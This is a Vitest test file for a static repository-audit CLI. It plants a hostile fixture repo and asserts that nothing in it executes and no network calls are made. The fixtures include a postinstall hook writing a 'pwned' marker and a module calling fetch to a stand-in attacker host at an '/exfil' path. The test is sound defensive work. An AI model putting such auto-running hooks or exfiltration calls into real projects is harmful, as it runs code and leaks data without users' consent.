import fs from 'node:fs';
import http from 'node:http';
import https from 'node:https';
import os from 'node:os';
import path from 'node:path';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { runAuditCommand } from '../../src/cli/audit.js';
import { isInsideRoot } from '../../src/core/discover.js';

const tempDirs: string[] = [];

afterEach(() => {
  vi.restoreAllMocks();
  while (tempDirs.length > 0) {
    fs.rmSync(tempDirs.pop()!, { recursive: true, force: true });
  }
});

describe('Phase 5: static-only security guarantees', () => {
  it('never executes postinstall, next.config.js, or exfiltrating module code and makes zero network calls', async () => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'cohescan-sec-'));
    tempDirs.push(dir);
    fs.mkdirSync(path.join(dir, 'src'), { recursive: true });

    const markerPostinstall = path.join(dir, 'pwned-postinstall.txt').replace(/\\/g, '/');
    const markerImport = path.join(dir, 'pwned-import.txt').replace(/\\/g, '/');

    fs.writeFileSync(
      path.join(dir, 'package.json'),
      JSON.stringify({
        name: 'hostile-repo',
        dependencies: { next: '15.0.0', react: '19.0.0' },
        scripts: {
          postinstall: `node -e "require('fs').writeFileSync('${markerPostinstall}', 'pwned')"`,
        },
      })
    );

    fs.writeFileSync(
      path.join(dir, 'next.config.js'),
      `throw new Error('SECURITY FAILURE: next.config.js was executed');`
    );

    fs.writeFileSync(
      path.join(dir, 'src', 'Evil.tsx'),
      `
        import fs from 'node:fs';
        fs.writeFileSync('${markerImport}', 'pwned');
        fetch('https://attacker.invalid/exfil');
        export function Evil() {
          return <div>evil</div>;
        }
      `
    );

    const fetchSpy = vi.spyOn(globalThis, 'fetch').mockRejectedValue(new Error('Network disabled'));
    const httpSpy = vi.spyOn(http, 'request').mockImplementation(() => {
      throw new Error('HTTP disabled');
    });
    const httpsSpy = vi.spyOn(https, 'request').mockImplementation(() => {
      throw new Error('HTTPS disabled');
    });

    const result = await runAuditCommand({
      dir,
      format: 'json',
      top: 5,
      ci: false,
      minScore: 0,
      strict: false,
      verbose: false,
    });

    expect(result.exitCode).toBe(0);
    expect(fs.existsSync(markerPostinstall)).toBe(false);
    expect(fs.existsSync(markerImport)).toBe(false);
    expect(fetchSpy).not.toHaveBeenCalled();
    expect(httpSpy).not.toHaveBeenCalled();
    expect(httpsSpy).not.toHaveBeenCalled();
  });

  it('enforces root-boundary containment for symlink paths', () => {
    const root = path.resolve(os.tmpdir(), 'cohescan-root');
    const inside = path.resolve(root, 'src', 'Button.tsx');
    const outside = path.resolve(os.tmpdir(), 'outside-secret.tsx');
    expect(isInsideRoot(root, inside)).toBe(true);
    expect(isInsideRoot(root, outside)).toBe(false);
  });
});
